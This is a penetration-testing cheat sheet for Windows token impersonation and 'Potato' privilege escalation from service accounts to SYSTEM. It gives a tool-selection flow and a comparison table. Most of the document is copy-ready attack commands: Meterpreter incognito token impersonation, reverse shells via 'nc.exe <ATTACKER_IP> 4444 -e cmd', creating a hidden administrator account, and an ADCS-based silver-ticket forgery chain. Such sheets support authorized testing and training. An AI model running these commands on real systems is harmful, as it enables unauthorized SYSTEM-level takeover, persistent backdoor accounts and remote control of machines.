# Windows Access Tokens & Potato Attacks

## Access Tokens

Windows tokens are temporary keys that maintain an authenticated session so a user or process can access resources without re-entering credentials.

| Token Type | Purpose |
| :--- | :--- |
| **Delegate** | Interactive sessions (e.g., local console login, RDP) |
| **Impersonate** | Non-interactive tasks (e.g., mapping network drives, domain logon scripts) |

### Meterpreter `incognito`

```text
load incognito
list_tokens -u
impersonate_token <DOMAIN>\<USERNAME>
getuid
```

## Potato Attacks (Service Account → `NT AUTHORITY\SYSTEM`)

Potato attacks trick a `SYSTEM`-level process into authenticating to an attacker-controlled endpoint, then impersonate the negotiated token.

**Core requirement (most potatoes)**: `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` (default on IIS AppPool, SQL Server, and Windows service accounts).

### Pre-Flight Checks

```cmd
whoami
whoami /priv
sc query spooler
systeminfo | findstr /i "OS Name"
```

### Decision Flow

```text
Do you have SeImpersonatePrivilege?
├── NO  → CertPotato (if ADCS available) or find SeImpersonate first
└── YES → What Windows version?
          ├── Pre-2019 → JuicyPotato (pick right CLSID)
          └── 2019 / 2022 / Win 10 / Win 11 →
                    ├── GodPotato (widest support, try first)
                    ├── PrintSpoofer (if Print Spooler is running)
                    ├── JuicyPotatoNG (modern alternative)
                    ├── CoercedPotato (if Print Spooler is stopped)
                    └── RoguePotato (if above fail, requires socat)
```

### Summary of Potato Tools

| Tool | Year | Works on Modern Windows | Key Mechanism / Notes |
| :--- | :--- | :--- | :--- |
| **Hot Potato** | 2016 | No (Patched MS16-075) | NBNS/WPAD spoof + HTTP→SMB NTLM relay |
| **RottenPotato** | 2016 | No (Patched 1809/2019) | DCOM/RPC (`CoGetInstanceFromIStorage`) + Incognito |
| **LonelyPotato** | 2017 | No (Deprecated) | RottenPotato without Meterpreter (`CreateProcessAsUser`) |
| **JuicyPotato** | 2018 | No (Patched 1809/2019) | Custom CLSID + COM listen port |
| **SweetPotato** | 2020 | Yes | C# collection (WinRM, PrintSpoofer, EfsRpc, DCOM) |
| **PrintSpoofer** | 2020 | Yes | Named Pipe + Print Spooler RPC |
| **RoguePotato** | 2020 | Yes | Remote OXID resolver via `socat` + Named Pipe |
| **GenericPotato** | 2021 | Yes | HTTP / Named Pipe listener for SSRF/coercion |
| **JuicyPotatoNG** | 2022 | Yes | Kerberos DCOM + `LogonUser` type 9 |
| **CertPotato** | 2022 | Yes | `Rubeus tgtdeleg` → ADCS Machine cert → Silver Ticket |
| **GodPotato** | 2023 | Yes | DCOM/RPC coercion (Server 2012–2022, Win 8–11) |
| **CoercedPotato** | 2023 | Yes | Multiple RPCs (MS-EFSR, MS-RPRN); works if Spooler stopped |

### Common Commands

#### JuicyPotato (Pre-2019)

```cmd
.\JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -t *
.\JuicyPotato.exe -l 1337 -p C:\shell.exe -c {e60687f7-01a1-40aa-86ac-db1cbf673334} -t *
```

#### SweetPotato

```cmd
.\SweetPotato.exe -p nc.exe -a "<ATTACKER_IP> 4444 -e cmd" -e WinRM
.\SweetPotato.exe -p cmd.exe -e EfsRpc
```

#### PrintSpoofer

```cmd
.\PrintSpoofer.exe -i -c cmd.exe
.\PrintSpoofer.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### RoguePotato

```bash
# On attacker machine
socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
```

```cmd
.\RoguePotato.exe -r <ATTACKER_IP> -e "cmd /c net user <USERNAME> <PASSWORD> /add" -l 9999
```

#### GenericPotato

```cmd
.\GenericPotato.exe -e HTTP -l 8000
.\GenericPotato.exe -e NamedPipe -l 9999
```

#### JuicyPotatoNG

```cmd
.\JuicyPotatoNG.exe -p C:\Windows\System32\cmd.exe -t *
.\JuicyPotatoNG.exe -p C:\Windows\System32\powershell.exe -t * -l 1337
```

#### GodPotato

```cmd
.\GodPotato.exe -cmd "cmd /c whoami"
.\GodPotato.exe -cmd "cmd /c net user <USERNAME> <PASSWORD> /add && net localgroup administrators <USERNAME> /add"
.\GodPotato.exe -cmd "cmd /c nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### CoercedPotato

```cmd
.\CoercedPotato.exe -c whoami
.\CoercedPotato.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### CertPotato (ADCS)

```cmd
.\Rubeus.exe tgtdeleg /nowrap
```

```bash
echo "<base64_ticket>" | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache

certipy req -k -target <CA_HOST> -ca <CA_NAME> -template Machine
certipy auth -pfx machine.pfx -no-save
impacket-ticketer -domain '<DOMAIN>' -domain-sid <SID> -spn 'cifs/<TARGET_HOST>' -nthash <NT_HASH> '<USERNAME>'
```
